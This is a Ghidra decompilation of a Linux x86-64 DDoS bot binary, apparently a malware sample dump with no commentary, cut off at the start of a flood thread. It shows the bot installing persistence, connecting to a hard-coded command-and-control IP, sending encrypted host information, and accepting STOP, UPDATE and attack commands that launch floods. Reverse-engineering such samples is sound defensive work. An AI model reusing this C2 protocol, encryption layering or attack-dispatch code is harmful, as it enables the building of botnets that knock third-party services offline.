/*
 * Decompiled by Ghidra 11.4.3
 * Program: 7c1e5f20180a736b_http_bot_x86_64
 * Arch: x86:LE:64:default
 */

// ---------------------------------------------------------
// Function: _DT_INIT @ 00101000
// ---------------------------------------------------------

int _DT_INIT(EVP_PKEY_CTX *ctx)

{
  int in_EAX;
  
  return in_EAX;
}


// ---------------------------------------------------------
// Function: FUN_00101010 @ 00101010
// ---------------------------------------------------------

void FUN_00101010(void)

{
  (*(code *)PTR_00117fd8)();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00101020 @ 00101020
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00101020(void)

{
  (*ram0x00117fe9)();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00101028 @ 00101028
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00101028(void)

{
  (*ram0x00117ff1)();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00101030 @ 00101030
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00101030(void)

{
  (*ram0x00117ff9)();
  return;
}


// ---------------------------------------------------------
// Function: exit @ 00101040
// ---------------------------------------------------------

void exit(int __status)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  size_t sVar5;
  size_t sVar6;
  ssize_t sVar7;
  long lVar8;
  byte *pbVar9;
  uint uVar10;
  undefined4 uVar11;
  long lVar12;
  long *in_FS_OFFSET;
  undefined4 uStack_8c8;
  undefined4 uStack_8c4;
  undefined8 uStack_8c0;
  undefined4 uStack_8b8;
  sockaddr sStack_8b0;
  utsname uStack_8a0;
  char acStack_710 [8];
  char acStack_708 [8];
  undefined1 auStack_700 [32];
  char acStack_6e0 [32];
  char acStack_6c0 [8];
  char acStack_6b8 [8];
  char acStack_6b0 [8];
  char acStack_6a8 [8];
  undefined4 uStack_6a0;
  byte abStack_690 [64];
  undefined1 auStack_650 [512];
  undefined4 uStack_450;
  short sStack_44c;
  long lStack_48;
  ulong uStack_38;
  
  iVar2 = 0;
  LOCK();
  iVar3 = *(int *)(*in_FS_OFFSET + 0x30);
  if (exit_lock_0 != 0) {
    iVar2 = exit_lock_0;
    iVar3 = exit_lock_0;
  }
  exit_lock_0 = iVar3;
  UNLOCK();
  if (iVar2 == *(int *)(*in_FS_OFFSET + 0x30)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (iVar2 != 0) {
    do {
      syscall();
    } while( true );
  }
  dummy();
  libc_exit_fini();
  __stdio_exit_needed();
  _Exit(__status);
  uVar11 = 0x15b6;
  uVar10 = 0;
  lStack_48 = in_FS_OFFSET[5];
  uStack_38 = (ulong)(uint)__status;
  install_persistence();
  uStack_6a0 = 0x65;
  uStack_8b8 = 0x1eda;
  uStack_8c0 = DAT_001154a0;
  acStack_6c0[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x10];
  acStack_6c0[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x11];
  acStack_6c0[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x12];
  acStack_6c0[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x13];
  acStack_6c0[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x14];
  acStack_6c0[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x15];
  acStack_6c0[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x16];
  acStack_6c0[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x17];
  acStack_6b8[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x18];
  acStack_6b8[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x19];
  acStack_6b8[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1a];
  acStack_6b8[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1b];
  acStack_6b8[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1c];
  acStack_6b8[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1d];
  acStack_6b8[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1e];
  acStack_6b8[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1f];
  acStack_6b0[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x20];
  acStack_6b0[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x21];
  acStack_6b0[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x22];
  acStack_6b0[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x23];
  acStack_6b0[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x24];
  acStack_6b0[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x25];
  acStack_6b0[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x26];
  acStack_6b0[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x27];
  acStack_6a8[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x28];
  acStack_6a8[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x29];
  acStack_6a8[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2a];
  acStack_6a8[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2b];
  acStack_6a8[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2c];
  acStack_6a8[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2d];
  acStack_6a8[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2e];
  acStack_6a8[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2f];
  acStack_710[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x30];
  acStack_710[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x31];
  acStack_710[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x32];
  acStack_710[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x33];
  acStack_710[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x34];
  acStack_710[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x35];
  acStack_710[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x36];
  acStack_710[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x37];
  acStack_708[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x38];
  acStack_708[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x39];
  acStack_708[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3a];
  acStack_708[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3b];
  acStack_708[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3c];
  acStack_708[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3d];
  acStack_708[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3e];
  acStack_708[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3f];
  do {
    iVar2 = socket(2,1,0);
    if (iVar2 < 0) {
LAB_001011d0:
      sleep(5);
    }
    else {
      sStack_8b0.sa_data[0] = '\0';
      sStack_8b0.sa_data[1] = '\0';
      sStack_8b0.sa_data[2] = '\0';
      sStack_8b0.sa_data[3] = '\0';
      sStack_8b0.sa_data[4] = '\0';
      sStack_8b0.sa_data[5] = '\0';
      sStack_8b0.sa_family = 2;
      sStack_8b0.sa_data[6] = '\0';
      sStack_8b0.sa_data[7] = '\0';
      sStack_8b0.sa_data[8] = '\0';
      sStack_8b0.sa_data[9] = '\0';
      sStack_8b0.sa_data[10] = '\0';
      sStack_8b0.sa_data[0xb] = '\0';
      sStack_8b0.sa_data[0xc] = '\0';
      sStack_8b0.sa_data[0xd] = '\0';
      sStack_8b0.sa_data._0_2_ = htons((uint16_t)uVar11);
      iVar3 = inet_pton(2,"2.26.252[.]209",sStack_8b0.sa_data + 2);
      if (iVar3 < 1) {
        close(iVar2);
        goto LAB_001011d0;
      }
      iVar3 = connect(iVar2,&sStack_8b0,0x10);
      if (iVar3 < 0) {
        close(iVar2);
        sleep(2);
      }
      else {
        pthread_mutex_lock((pthread_mutex_t *)sock_lock);
        global_c2_sock = iVar2;
        pthread_mutex_unlock((pthread_mutex_t *)sock_lock);
        iVar3 = uname(&uStack_8a0);
        if (iVar3 == 0) {
          snprintf((char *)abStack_690,0x3e,"%s",uStack_8a0.machine);
        }
        sVar5 = strlen((char *)abStack_690);
        *(undefined2 *)(abStack_690 + sVar5) = DAT_001154e8;
        sVar5 = strlen((char *)abStack_690);
        chacha20_encrypt_stream(abStack_690,sVar5,acStack_6c0,acStack_710,1);
        if ((sVar5 != 0) && (abStack_690[0] = abStack_690[0] ^ 0x50, sVar5 != 1)) {
          sVar6 = 1;
          pbVar9 = abStack_690;
          do {
            cVar1 = (char)sVar6;
            pbVar9 = pbVar9 + 1;
            uVar4 = (uint)sVar6;
            sVar6 = sVar6 + 1;
            *pbVar9 = (*pbVar9 ^ acStack_6c0[uVar4 & 0x1f] + cVar1) + cVar1 * '\x03';
          } while (sVar5 != sVar6);
        }
        sVar5 = strlen((char *)abStack_690);
        send(iVar2,abStack_690,sVar5,0x4000);
        while( true ) {
          sVar7 = recv(iVar2,&uStack_450,0x3ff,0);
          iVar3 = (int)sVar7;
          if (iVar3 < 1) break;
          uStack_450 = uStack_450 ^ 0x50;
          lVar12 = (long)iVar3;
          if (iVar3 != 1) {
            lVar8 = 1;
            pbVar9 = (byte *)&uStack_450;
            do {
              pbVar9 = pbVar9 + 1;
              uVar4 = (uint)lVar8;
              cVar1 = (char)lVar8;
              lVar8 = lVar8 + 1;
              *pbVar9 = acStack_6c0[uVar4 & 0x1f] + cVar1 ^ *pbVar9 + cVar1 * -3;
            } while (lVar12 != lVar8);
          }
          chacha20_encrypt_stream(&uStack_450,lVar12,acStack_6c0,acStack_710,1);
          *(undefined1 *)((long)&uStack_450 + lVar12) = 0;
          if (uStack_450 == 0x504f5453) {
            pthread_mutex_lock((pthread_mutex_t *)attack_lock);
            attack_running = 0;
            pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
          }
          else if ((uStack_450 == 0x41445055) && (sStack_44c == 0x4554)) {
            iVar3 = sscanf((char *)&uStack_450,"UPDATE %s",auStack_650);
            if (iVar3 == 1) {
              handle_update(auStack_650);
            }
          }
          else {
            iVar3 = sscanf((char *)&uStack_450,"%d %s %s %s %d",&uStack_8c8,auStack_700,auStack_650,
                           acStack_6e0,&uStack_8c4);
            if (4 < iVar3) {
              uVar4 = atoi(acStack_6e0);
              start_attack(uStack_8c8,auStack_700,auStack_650,uVar4 & 0xffff,uStack_8c4);
            }
          }
        }
        pthread_mutex_lock((pthread_mutex_t *)sock_lock);
        global_c2_sock = 0xffffffff;
        pthread_mutex_unlock((pthread_mutex_t *)sock_lock);
        close(iVar2);
        sleep(3);
      }
    }
    uVar10 = (uVar10 + 1) % 3;
    uVar11 = *(undefined4 *)((long)&uStack_8c0 + (long)(int)uVar10 * 4);
  } while( true );
}


// ---------------------------------------------------------
// Function: main @ 001010c0
// ---------------------------------------------------------

void main(void)

{
  char cVar1;
  uint uVar2;
  int __fd;
  int iVar3;
  uint uVar4;
  size_t sVar5;
  size_t sVar6;
  ssize_t sVar7;
  long lVar8;
  byte *pbVar9;
  undefined4 uVar10;
  long lVar11;
  long in_FS_OFFSET;
  undefined4 local_8c0;
  undefined4 local_8bc;
  undefined8 local_8b8;
  undefined4 local_8b0;
  sockaddr local_8a8;
  utsname local_898;
  char local_708 [8];
  char acStack_700 [8];
  undefined1 local_6f8 [32];
  char local_6d8 [32];
  char local_6b8 [8];
  char acStack_6b0 [8];
  char local_6a8 [8];
  char acStack_6a0 [8];
  undefined4 local_698;
  byte local_688 [64];
  undefined1 local_648 [512];
  undefined4 local_448;
  short local_444;
  undefined8 local_40;
  
  uVar10 = 0x15b6;
  uVar2 = 0;
  local_40 = *(undefined8 *)(in_FS_OFFSET + 0x28);
  install_persistence();
  local_698 = 0x65;
  local_8b0 = 0x1eda;
  local_8b8 = DAT_001154a0;
  local_6b8[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x10];
  local_6b8[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x11];
  local_6b8[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x12];
  local_6b8[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x13];
  local_6b8[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x14];
  local_6b8[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x15];
  local_6b8[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x16];
  local_6b8[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x17];
  acStack_6b0[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x18];
  acStack_6b0[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x19];
  acStack_6b0[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1a];
  acStack_6b0[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1b];
  acStack_6b0[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1c];
  acStack_6b0[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1d];
  acStack_6b0[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1e];
  acStack_6b0[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x1f];
  local_6a8[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x20];
  local_6a8[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x21];
  local_6a8[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x22];
  local_6a8[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x23];
  local_6a8[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x24];
  local_6a8[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x25];
  local_6a8[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x26];
  local_6a8[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x27];
  acStack_6a0[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x28];
  acStack_6a0[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x29];
  acStack_6a0[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2a];
  acStack_6a0[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2b];
  acStack_6a0[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2c];
  acStack_6a0[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2d];
  acStack_6a0[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2e];
  acStack_6a0[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x2f];
  local_708[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x30];
  local_708[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x31];
  local_708[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x32];
  local_708[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x33];
  local_708[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x34];
  local_708[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x35];
  local_708[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x36];
  local_708[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x37];
  acStack_700[0] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x38];
  acStack_700[1] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x39];
  acStack_700[2] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3a];
  acStack_700[3] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3b];
  acStack_700[4] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3c];
  acStack_700[5] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3d];
  acStack_700[6] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3e];
  acStack_700[7] = s_expand_3_tbyte_kPoseidonCustomCh_001153c0[0x3f];
  do {
    __fd = socket(2,1,0);
    if (__fd < 0) {
LAB_001011d0:
      sleep(5);
    }
    else {
      local_8a8.sa_data[0] = '\0';
      local_8a8.sa_data[1] = '\0';
      local_8a8.sa_data[2] = '\0';
      local_8a8.sa_data[3] = '\0';
      local_8a8.sa_data[4] = '\0';
      local_8a8.sa_data[5] = '\0';
      local_8a8.sa_family = 2;
      local_8a8.sa_data[6] = '\0';
      local_8a8.sa_data[7] = '\0';
      local_8a8.sa_data[8] = '\0';
      local_8a8.sa_data[9] = '\0';
      local_8a8.sa_data[10] = '\0';
      local_8a8.sa_data[0xb] = '\0';
      local_8a8.sa_data[0xc] = '\0';
      local_8a8.sa_data[0xd] = '\0';
      local_8a8.sa_data._0_2_ = htons((uint16_t)uVar10);
      iVar3 = inet_pton(2,"2.26.252[.]209",local_8a8.sa_data + 2);
      if (iVar3 < 1) {
        close(__fd);
        goto LAB_001011d0;
      }
      iVar3 = connect(__fd,&local_8a8,0x10);
      if (iVar3 < 0) {
        close(__fd);
        sleep(2);
      }
      else {
        pthread_mutex_lock((pthread_mutex_t *)sock_lock);
        global_c2_sock = __fd;
        pthread_mutex_unlock((pthread_mutex_t *)sock_lock);
        iVar3 = uname(&local_898);
        if (iVar3 == 0) {
          snprintf((char *)local_688,0x3e,"%s",local_898.machine);
        }
        sVar5 = strlen((char *)local_688);
        *(undefined2 *)(local_688 + sVar5) = DAT_001154e8;
        sVar5 = strlen((char *)local_688);
        chacha20_encrypt_stream(local_688,sVar5,local_6b8,local_708,1);
        if ((sVar5 != 0) && (local_688[0] = local_688[0] ^ 0x50, sVar5 != 1)) {
          sVar6 = 1;
          pbVar9 = local_688;
          do {
            cVar1 = (char)sVar6;
            pbVar9 = pbVar9 + 1;
            uVar4 = (uint)sVar6;
            sVar6 = sVar6 + 1;
            *pbVar9 = (*pbVar9 ^ local_6b8[uVar4 & 0x1f] + cVar1) + cVar1 * '\x03';
          } while (sVar5 != sVar6);
        }
        sVar5 = strlen((char *)local_688);
        send(__fd,local_688,sVar5,0x4000);
        while( true ) {
          sVar7 = recv(__fd,&local_448,0x3ff,0);
          iVar3 = (int)sVar7;
          if (iVar3 < 1) break;
          local_448 = local_448 ^ 0x50;
          lVar11 = (long)iVar3;
          if (iVar3 != 1) {
            lVar8 = 1;
            pbVar9 = (byte *)&local_448;
            do {
              pbVar9 = pbVar9 + 1;
              uVar4 = (uint)lVar8;
              cVar1 = (char)lVar8;
              lVar8 = lVar8 + 1;
              *pbVar9 = local_6b8[uVar4 & 0x1f] + cVar1 ^ *pbVar9 + cVar1 * -3;
            } while (lVar11 != lVar8);
          }
          chacha20_encrypt_stream(&local_448,lVar11,local_6b8,local_708,1);
          *(undefined1 *)((long)&local_448 + lVar11) = 0;
          if (local_448 == 0x504f5453) {
            pthread_mutex_lock((pthread_mutex_t *)attack_lock);
            attack_running = 0;
            pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
          }
          else if ((local_448 == 0x41445055) && (local_444 == 0x4554)) {
            iVar3 = sscanf((char *)&local_448,"UPDATE %s",local_648);
            if (iVar3 == 1) {
              handle_update(local_648);
            }
          }
          else {
            iVar3 = sscanf((char *)&local_448,"%d %s %s %s %d",&local_8c0,local_6f8,local_648,
                           local_6d8,&local_8bc);
            if (4 < iVar3) {
              uVar4 = atoi(local_6d8);
              start_attack(local_8c0,local_6f8,local_648,uVar4 & 0xffff,local_8bc);
            }
          }
        }
        pthread_mutex_lock((pthread_mutex_t *)sock_lock);
        global_c2_sock = 0xffffffff;
        pthread_mutex_unlock((pthread_mutex_t *)sock_lock);
        close(__fd);
        sleep(3);
      }
    }
    uVar2 = (uVar2 + 1) % 3;
    uVar10 = *(undefined4 *)((long)&local_8b8 + (long)(int)uVar2 * 4);
  } while( true );
}


// ---------------------------------------------------------
// Function: _start @ 0010159b
// ---------------------------------------------------------

void processEntry _start(void)

{
  Elf64_DynTag *pEVar1;
  long lVar2;
  Elf64_DynTag EVar3;
  long lVar4;
  ulong *puVar5;
  long *plVar6;
  long *plVar7;
  ulong uVar8;
  qword *pqVar9;
  Elf64_Dyn *pEVar10;
  ulong *puVar11;
  int *piVar12;
  ulong auStack_238 [3];
  int *piStack_220;
  long lStack_218;
  long lStack_210;
  long lStack_200;
  ulong auStack_138 [37];
  ulong auStack_10 [2];
  
  pEVar10 = _DYNAMIC;
  auStack_10[1] = 0x1015b1;
  piVar12 = (int *)register0x00000020;
  _start_c();
  lVar4 = (long)(*piVar12 + 1);
  lVar2 = *(long *)(piVar12 + lVar4 * 2 + 2);
  while (lVar2 != 0) {
    lVar4 = lVar4 + 1;
    lVar2 = *(long *)(piVar12 + lVar4 * 2 + 2);
  }
  puVar5 = auStack_238;
  do {
    *puVar5 = 0;
    puVar11 = puVar5 + 2;
    puVar5[1] = 0;
    puVar5 = puVar11;
  } while (auStack_138 != puVar11);
  puVar5 = (ulong *)((long)(piVar12 + lVar4 * 2 + 4) + 8);
  uVar8 = *(ulong *)(piVar12 + lVar4 * 2 + 4);
  while (uVar8 != 0) {
    if (uVar8 < 0x20) {
      auStack_238[uVar8] = *puVar5;
    }
    puVar11 = puVar5 + 1;
    puVar5 = puVar5 + 2;
    uVar8 = *puVar11;
  }
  auStack_138[0] = 0;
  puVar5 = auStack_138 + 1;
  do {
    *puVar5 = 0;
    puVar11 = puVar5 + 2;
    puVar5[1] = 0;
    puVar5 = puVar11;
  } while (auStack_10 != puVar11);
  pqVar9 = &pEVar10->d_val;
  EVar3 = pEVar10->d_tag;
  while (EVar3 != DT_NULL) {
    if (EVar3 < DT_RELRENT) {
      auStack_138[EVar3] = *pqVar9;
    }
    pEVar1 = pqVar9 + 1;
    pqVar9 = pqVar9 + 2;
    EVar3 = *pEVar1;
  }
  if (lStack_200 == 0) {
    while (lStack_210 != 0) {
      lStack_210 = lStack_210 + -1;
      if (*piStack_220 == 2) {
        lStack_200 = (long)pEVar10 - *(long *)(piStack_220 + 4);
        break;
      }
      piStack_220 = (int *)((long)piStack_220 + lStack_218);
    }
  }
  if (auStack_138[0x12] != 0) {
    plVar6 = (long *)(auStack_138[0x11] + lStack_200);
    plVar7 = (long *)((long)plVar6 + auStack_138[0x12]);
    do {
      if (((uint)plVar6[1] & 0x7fffffff) == 8) {
        *(long *)(*plVar6 + lStack_200) = *(long *)(*plVar6 + lStack_200) + lStack_200;
      }
      plVar6 = plVar6 + 2;
    } while (plVar6 != plVar7);
  }
  if (auStack_138[8] != 0) {
    plVar6 = (long *)(auStack_138[7] + lStack_200);
    plVar7 = (long *)((long)plVar6 + auStack_138[8]);
    do {
      if (((uint)plVar6[1] & 0x7fffffff) == 8) {
        *(long *)(*plVar6 + lStack_200) = plVar6[2] + lStack_200;
      }
      plVar6 = plVar6 + 3;
    } while (plVar6 != plVar7);
  }
  if (auStack_138[0x23] != 0) {
    plVar7 = (long *)0x0;
    puVar11 = (ulong *)(auStack_138[0x24] + lStack_200);
    puVar5 = (ulong *)((long)puVar11 + auStack_138[0x23]);
    do {
      while (uVar8 = *puVar11, (uVar8 & 1) == 0) {
        plVar7 = (long *)(uVar8 + lStack_200);
        puVar11 = puVar11 + 1;
        *plVar7 = *plVar7 + lStack_200;
        plVar7 = plVar7 + 1;
        if (puVar11 == puVar5) goto __dls2;
      }
      uVar8 = uVar8 >> 1;
      plVar6 = plVar7;
      if (uVar8 != 0) {
        for (; ((uVar8 & 1) == 0 || (*plVar6 = *plVar6 + lStack_200, uVar8 >> 1 != 0));
            uVar8 = uVar8 >> 1) {
          plVar6 = plVar6 + 1;
        }
      }
      puVar11 = puVar11 + 1;
      plVar7 = plVar7 + 0x3f;
    } while (puVar11 != puVar5);
  }
__dls2:
  __libc_start_main(main,*piVar12,piVar12 + 2,_DT_INIT,_DT_FINI,0);
  return;
}


// ---------------------------------------------------------
// Function: _start_c @ 001015c0
// ---------------------------------------------------------

void _start_c(int *param_1,ulong *param_2)

{
  long lVar1;
  long lVar2;
  ulong *puVar3;
  long *plVar4;
  long *plVar5;
  ulong uVar6;
  ulong *puVar7;
  ulong local_238 [3];
  int *local_220;
  long local_218;
  long local_210;
  long local_200;
  ulong local_138 [37];
  ulong local_10 [2];
  
  lVar2 = (long)(*param_1 + 1);
  lVar1 = *(long *)(param_1 + lVar2 * 2 + 2);
  while (lVar1 != 0) {
    lVar2 = lVar2 + 1;
    lVar1 = *(long *)(param_1 + lVar2 * 2 + 2);
  }
  puVar3 = local_238;
  do {
    *puVar3 = 0;
    puVar7 = puVar3 + 2;
    puVar3[1] = 0;
    puVar3 = puVar7;
  } while (local_138 != puVar7);
  puVar3 = (ulong *)((long)(param_1 + lVar2 * 2 + 4) + 8);
  uVar6 = *(ulong *)(param_1 + lVar2 * 2 + 4);
  while (uVar6 != 0) {
    if (uVar6 < 0x20) {
      local_238[uVar6] = *puVar3;
    }
    puVar7 = puVar3 + 1;
    puVar3 = puVar3 + 2;
    uVar6 = *puVar7;
  }
  local_138[0] = 0;
  puVar3 = local_138 + 1;
  do {
    *puVar3 = 0;
    puVar7 = puVar3 + 2;
    puVar3[1] = 0;
    puVar3 = puVar7;
  } while (local_10 != puVar7);
  puVar3 = param_2 + 1;
  uVar6 = *param_2;
  while (uVar6 != 0) {
    if (uVar6 < 0x25) {
      local_138[uVar6] = *puVar3;
    }
    puVar7 = puVar3 + 1;
    puVar3 = puVar3 + 2;
    uVar6 = *puVar7;
  }
  if (local_200 == 0) {
    while (local_210 != 0) {
      local_210 = local_210 + -1;
      if (*local_220 == 2) {
        local_200 = (long)param_2 - *(long *)(local_220 + 4);
        break;
      }
      local_220 = (int *)((long)local_220 + local_218);
    }
  }
  if (local_138[0x12] != 0) {
    plVar4 = (long *)(local_138[0x11] + local_200);
    plVar5 = (long *)((long)plVar4 + local_138[0x12]);
    do {
      if (((uint)plVar4[1] & 0x7fffffff) == 8) {
        *(long *)(*plVar4 + local_200) = *(long *)(*plVar4 + local_200) + local_200;
      }
      plVar4 = plVar4 + 2;
    } while (plVar4 != plVar5);
  }
  if (local_138[8] != 0) {
    plVar4 = (long *)(local_138[7] + local_200);
    plVar5 = (long *)((long)plVar4 + local_138[8]);
    do {
      if (((uint)plVar4[1] & 0x7fffffff) == 8) {
        *(long *)(*plVar4 + local_200) = plVar4[2] + local_200;
      }
      plVar4 = plVar4 + 3;
    } while (plVar4 != plVar5);
  }
  if (local_138[0x23] != 0) {
    plVar5 = (long *)0x0;
    puVar7 = (ulong *)(local_138[0x24] + local_200);
    puVar3 = (ulong *)((long)puVar7 + local_138[0x23]);
    do {
      while (uVar6 = *puVar7, (uVar6 & 1) == 0) {
        plVar5 = (long *)(uVar6 + local_200);
        puVar7 = puVar7 + 1;
        *plVar5 = *plVar5 + local_200;
        plVar5 = plVar5 + 1;
        if (puVar7 == puVar3) goto __dls2;
      }
      uVar6 = uVar6 >> 1;
      plVar4 = plVar5;
      if (uVar6 != 0) {
        for (; ((uVar6 & 1) == 0 || (*plVar4 = *plVar4 + local_200, uVar6 >> 1 != 0));
            uVar6 = uVar6 >> 1) {
          plVar4 = plVar4 + 1;
        }
      }
      puVar7 = puVar7 + 1;
      plVar5 = plVar5 + 0x3f;
    } while (puVar7 != puVar3);
  }
__dls2:
  __libc_start_main(main,*param_1,param_1 + 2,_DT_INIT,_DT_FINI,0);
  return;
}


// ---------------------------------------------------------
// Function: __dls2 @ 001018f0
// ---------------------------------------------------------

void __dls2(undefined8 param_1,undefined4 *param_2)

{
  __libc_start_main(main,*param_2,param_2 + 2,_DT_INIT,_DT_FINI,0);
  return;
}


// ---------------------------------------------------------
// Function: deregister_tm_clones @ 00101920
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00101933) */
/* WARNING: Removing unreachable block (ram,0x0010193f) */

void deregister_tm_clones(void)

{
  return;
}


// ---------------------------------------------------------
// Function: register_tm_clones @ 00101950
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00101974) */
/* WARNING: Removing unreachable block (ram,0x00101980) */

void register_tm_clones(void)

{
  return;
}


// ---------------------------------------------------------
// Function: __do_global_dtors_aux @ 00101990
// ---------------------------------------------------------

void __do_global_dtors_aux(void)

{
  if (completed_1 == '\0') {
    if (PTR_00117fe8 != (undefined *)0x0) {
      FUN_00101020(__dso_handle);
    }
    deregister_tm_clones();
    if (PTR_00117ff0 != (undefined *)0x0) {
      FUN_00101028(&fde_001166b0);
    }
    completed_1 = 1;
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: frame_dummy @ 001019f0
// ---------------------------------------------------------

void frame_dummy(void)

{
  if (DAT_00117ff8 != 0) {
    FUN_00101030(&fde_001166b0,object_0);
    register_tm_clones();
    return;
  }
  register_tm_clones();
  return;
}


// ---------------------------------------------------------
// Function: ts3_flood_thread @ 00101a40
// ---------------------------------------------------------

undefined8 ts3_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  undefined8 local_3c;
  undefined4 local_34;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
